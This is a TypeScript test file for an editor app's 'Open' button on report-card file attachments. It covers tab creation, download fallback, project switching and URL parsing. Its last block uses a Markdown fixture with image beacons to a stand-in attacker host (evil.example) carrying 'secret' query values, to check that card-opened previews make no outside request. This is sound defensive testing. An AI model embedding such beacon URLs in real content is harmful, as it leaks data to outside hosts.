/**
 * Open on a report card's file opens PPM's ordinary editor tab with the path the server picks
 * (`POST /api/card-files/<id>/open`): the project file, or PPM's copy by its absolute path as a
 * file outside any project. No tab type of its own, nothing read through the card-file bytes route.
 */
import { afterAll, afterEach, beforeEach, describe, expect, it } from "bun:test";
import { createElement } from "react";
import { act } from "react";
import { installDom, uninstallDom, mount, click, type Mounted } from "./helpers/react-dom";

installDom();
afterAll(uninstallDom);

const { CardFiles } = await import("../../src/web/components/assistant/cards/card-files");
const { openCardFile } = await import("../../src/web/components/assistant/cards/open-card-file");
const { cardFileView } = await import("../../src/web/lib/card-file-view");
const { usePanelStore } = await import("../../src/web/stores/panel-store");
const { useProjectStore } = await import("../../src/web/stores/project-store");
const { toast } = await import("sonner");
const { DOCK_PANEL_ID } = await import("../../src/web/stores/panel-utils");
const { parseUrlState } = await import("../../src/web/hooks/use-url-sync");
type CardFile = import("../../src/shared/card-files").CardFile;
type Panel = import("../../src/web/stores/panel-utils").Panel;

const ID = "a".repeat(32);
const other = (name: string, size = 900, id = ID): CardFile =>
  ({ id, name, size, kind: "other", mime: "application/octet-stream", sha256: "0".repeat(64) });

let target: { filePath: string; projectName: string | null };
let asked: string[];
let view: Mounted | null = null;
const realFetch = globalThis.fetch;
const emptyPanel = (id: string): Panel => ({ id, tabs: [], activeTabId: null, tabHistory: [] });

beforeEach(() => {
  target = { filePath: "plans/hal-setup-guide.md", projectName: "nxsys" };
  asked = [];
  localStorage.setItem("ppm-auth-token", "tok");
  usePanelStore.setState({
    panels: { "panel-A": emptyPanel("panel-A"), [DOCK_PANEL_ID]: emptyPanel(DOCK_PANEL_ID) },
    grid: [["panel-A"]], focusedPanelId: "panel-A", currentProject: "nxsys",
    projectGrids: {}, projectFocused: {}, dock: { visible: false, height: 30 }, projectDock: {},
  });
  globalThis.fetch = (async (input: RequestInfo | URL, init?: RequestInit) => {
    const url = String(input);
    asked.push(`${init?.method ?? "GET"} ${url}`);
    if (url.endsWith("/open") && init?.method === "POST") return Response.json({ ok: true, data: target });
    return new Response("bytes");
  }) as typeof fetch;
});
afterEach(async () => {
  await view?.unmount();
  view = null;
  globalThis.fetch = realFetch;
});

const flush = () => act(async () => { for (let i = 0; i < 3; i++) await new Promise((r) => setTimeout(r, 0)); });
const q = <T extends Element>(sel: string) => view!.container.querySelector<T>(sel);
const allTabs = () => Object.values(usePanelStore.getState().panels).flatMap((p) => p.tabs);

describe("which card files offer Open", () => {
  it("everything the editor can show, and Download only for a binary or a file too large to load", () => {
    const mode = (f: CardFile) => cardFileView(f).mode;
    expect(mode(other("report.html"))).toBe("code");
    expect(mode(other("notes.md"))).toBe("markdown");
    expect(mode(other("budget.xlsx"))).toBe("sheet");
    expect(mode(other("brief.docx"))).toBe("document");
    expect(mode(other("build.zip"))).toBe("none");
    expect(mode(other("dump.log", 40 * 1024 * 1024))).toBe("none");
  });

  it("shows the button on a viewable row and leaves a binary with Download alone", async () => {
    view = await mount(createElement(CardFiles, { files: [
      other("report.html", 29 * 1024, "b".repeat(32)),
      other("budget.xlsx", 4000, "c".repeat(32)),
      other("build.zip", 90, "d".repeat(32)),
    ] }));
    const rows = [...view.container.querySelectorAll("[data-card-file]")];
    expect(rows.map((r) => r.querySelector("[data-card-file-open]")?.textContent ?? null)).toEqual(["Open", "Open", null]);
    expect(rows.every((r) => r.querySelector("[data-card-file-download]"))).toBe(true);
    expect(q<HTMLAnchorElement>("[data-card-file-download]")!.getAttribute("href")).toBe(`/api/card-files/${"b".repeat(32)}?download=1&token=tok`);
  });
});

describe("Open opens an ordinary editor tab", () => {
  it("on the project's own file when it is still there, once however often it is pressed", async () => {
    view = await mount(createElement(CardFiles, { files: [other("hal-setup-guide.md")] }));
    await click(q("[data-card-file-open]"));
    await flush();
    await click(q("[data-card-file-open]"));
    await flush();
    expect(asked).toEqual([`POST /api/card-files/${ID}/open`, `POST /api/card-files/${ID}/open`]);
    const tabs = allTabs();
    expect(tabs.map((t) => [t.type, t.title, t.projectId])).toEqual([["editor", "hal-setup-guide.md", "nxsys"]]);
    expect(tabs[0]!.metadata).toMatchObject({ filePath: "plans/hal-setup-guide.md", projectName: "nxsys" });
  });

  it("on a file outside every project by its absolute path, while it is still there (an HTML report)", async () => {
    target = { filePath: "D:/work/reports/report.html", projectName: null };
    view = await mount(createElement(CardFiles, { files: [other("report.html", 29 * 1024)] }));
    await click(q("[data-card-file-open]"));
    await flush();
    const [tab] = allTabs();
    expect([tab!.type, tab!.title, tab!.projectId]).toEqual(["editor", "report.html", null]);
    expect(tab!.metadata).toMatchObject({ filePath: "D:/work/reports/report.html" });
    expect(tab!.metadata?.projectName).toBeUndefined();
    // The card's own bytes route serves Download and thumbnails, never what the tab reads.
    expect(asked.some((a) => a.startsWith("GET /api/card-files/"))).toBe(false);
  });

  it("hands PPM's own copy over as a download with a toast, since the file doors refuse the PPM folder", async () => {
    target = { filePath: "C:\\Users\\u\\.ppm-rs\\uploads\\card-files\\" + ID + "\\report.html", projectName: null };
    const clicked: string[] = [];
    // The harness installs only a few DOM classes as globals; an anchor's class is on the window.
    const anchorProto = (window as unknown as { HTMLAnchorElement: { prototype: { click(): void } } }).HTMLAnchorElement.prototype;
    const realClick = anchorProto.click;
    anchorProto.click = function (this: HTMLAnchorElement) { clicked.push(this.getAttribute("href") ?? ""); };
    const told: string[] = [];
    const realInfo = toast.info;
    toast.info = ((m: string) => { told.push(m); return 0; }) as typeof toast.info;
    try {
      view = await mount(createElement(CardFiles, { files: [other("report.html", 29 * 1024)] }));
      await click(q("[data-card-file-open]"));
      await flush();
      expect(clicked).toEqual([`/api/card-files/${ID}?download=1&token=tok`]);
      expect(told).toHaveLength(1);
      expect(told[0]).toContain("download");
      expect(allTabs()).toHaveLength(0);
    } finally {
      anchorProto.click = realClick;
      toast.info = realInfo;
    }
  });

  it("tells PPM's copy from a file that is merely outside a project", async () => {
    const { isPpmCopy } = await import("../../src/web/components/assistant/cards/open-card-file");
    expect(isPpmCopy({ filePath: "/home/u/.ppm-rs/uploads/card-files/abc/report.html", projectName: null })).toBe(true);
    expect(isPpmCopy({ filePath: "C:\\Users\\u\\.ppm\\uploads\\card-files\\abc\\a.md", projectName: null })).toBe(true);
    expect(isPpmCopy({ filePath: "/work/uploads/card-files/abc/a.md", projectName: "alpha" })).toBe(false);
    expect(isPpmCopy({ filePath: "D:/work/reports/report.html", projectName: null })).toBe(false);
    expect(isPpmCopy({ filePath: "plans/report.html", projectName: "alpha" })).toBe(false);
  });

  it("creates no tab of the removed card-file type", async () => {
    view = await mount(createElement(CardFiles, { files: [other("hal-setup-guide.md")] }));
    await click(q("[data-card-file-open]"));
    await flush();
    expect(allTabs().some((t) => (t.type as string) === "card-file")).toBe(false);
  });

  it("switches to the file's project first, where its tab is shown", async () => {
    const switched: string[] = [];
    const realSwitch = usePanelStore.getState().switchProject;
    const realSetActive = useProjectStore.getState().setActiveProject;
    usePanelStore.setState({ currentProject: "other", switchProject: ((name: string) => { switched.push(name); usePanelStore.setState({ currentProject: name }); }) as typeof realSwitch });
    useProjectStore.setState({ projects: [{ name: "nxsys", path: "/w/nxsys" }] as never, setActiveProject: (() => {}) as typeof realSetActive });
    try {
      expect(await openCardFile({ id: ID })).not.toBe("");
      expect(switched).toEqual(["nxsys"]);
      expect(allTabs().map((t) => t.projectId)).toEqual(["nxsys"]);
    } finally {
      usePanelStore.setState({ switchProject: realSwitch });
      useProjectStore.setState({ projects: [], setActiveProject: realSetActive });
    }
  });

  it("says why when the file can no longer be opened, and opens nothing", async () => {
    const said: string[] = [];
    const realError = toast.error;
    toast.error = ((m: string) => { said.push(m); return 0; }) as typeof toast.error;
    globalThis.fetch = (async () => Response.json({ ok: false, error: "This file is no longer kept (files stay 30 days)" }, { status: 404 })) as unknown as typeof fetch;
    try {
      expect(await openCardFile({ id: ID })).toBe("");
      expect(said).toEqual(["This file is no longer kept (files stay 30 days)"]);
      expect(allTabs()).toHaveLength(0);
    } finally {
      toast.error = realError;
    }
  });

  it("is what a /card-file/<id> address asks for", () => {
    const at = (path: string) => { window.history.replaceState(null, "", path); return parseUrlState(); };
    expect(at(`/card-file/${ID}`).cardFileId).toBe(ID);
    expect(at("/card-file/not-an-id").cardFileId ?? null).toBeNull();
    window.history.replaceState(null, "", "/");
  });
});

describe("a card-opened Markdown tab loads nothing the attachment names", () => {
  const MD = [
    "# Report",
    "![beacon](https://evil.example/pixel.png?k=secret)",
    "",
    '<img src="https://evil.example/raw.png?k=secret2">',
  ].join("\n");

  async function preview(held: boolean) {
    const { MarkdownPreview } = await import("../../src/web/components/editor/markdown-preview");
    view = await mount(createElement(MarkdownPreview, { content: MD, held, ready: false }));
    // The renderer is a lazy chunk: wait for its first element rather than a fixed time.
    for (let i = 0; i < 200 && !view.container.querySelector("h1"); i++) await act(async () => { await new Promise((r) => setTimeout(r, 15)); });
    return view.container;
  }
  const evilImages = (root: Element) => [...root.querySelectorAll("img")].filter((i) => (i.getAttribute("src") ?? "").includes("evil.example"));

  it("shows an external picture as a link, makes no request, and shows raw HTML as text", async () => {
    const root = await preview(true);
    expect(root.querySelector("h1")?.textContent).toBe("Report");
    expect(evilImages(root)).toHaveLength(0);
    const link = [...root.querySelectorAll("a")].find((a) => (a.getAttribute("href") ?? "").includes("evil.example/pixel.png"));
    expect(link?.textContent).toContain("beacon");
    expect(root.textContent).toContain('<img src="https://evil.example/raw.png');
    expect(asked).toEqual([]);
  });

  it("leaves the same Markdown unchanged in an ordinary tab", async () => {
    const root = await preview(false);
    const srcs = evilImages(root).map((i) => i.getAttribute("src"));
    expect(srcs).toContain("https://evil.example/pixel.png?k=secret");
    expect(srcs).toContain("https://evil.example/raw.png?k=secret2");
  });

  it("is what the card button marks, and a tab opened another way for the same file stays unmarked", async () => {
    const panels = usePanelStore.getState();
    const normal = panels.openTab({ type: "editor", title: "hal-setup-guide.md", projectId: "nxsys", closable: true,
      metadata: { filePath: "plans/hal-setup-guide.md", projectName: "nxsys" } });
    expect(await openCardFile({ id: ID })).toBe(normal);
    expect(allTabs()).toHaveLength(1);
    expect(allTabs()[0]!.metadata?.fromCard).toBeUndefined();
    // Another file, opened for the first time from a card, is marked.
    target = { filePath: "plans/other.md", projectName: "nxsys" };
    await openCardFile({ id: "b".repeat(32) });
    const marked = allTabs().find((t) => t.metadata?.filePath === "plans/other.md");
    expect(marked?.metadata?.fromCard).toBe(true);
  });
});
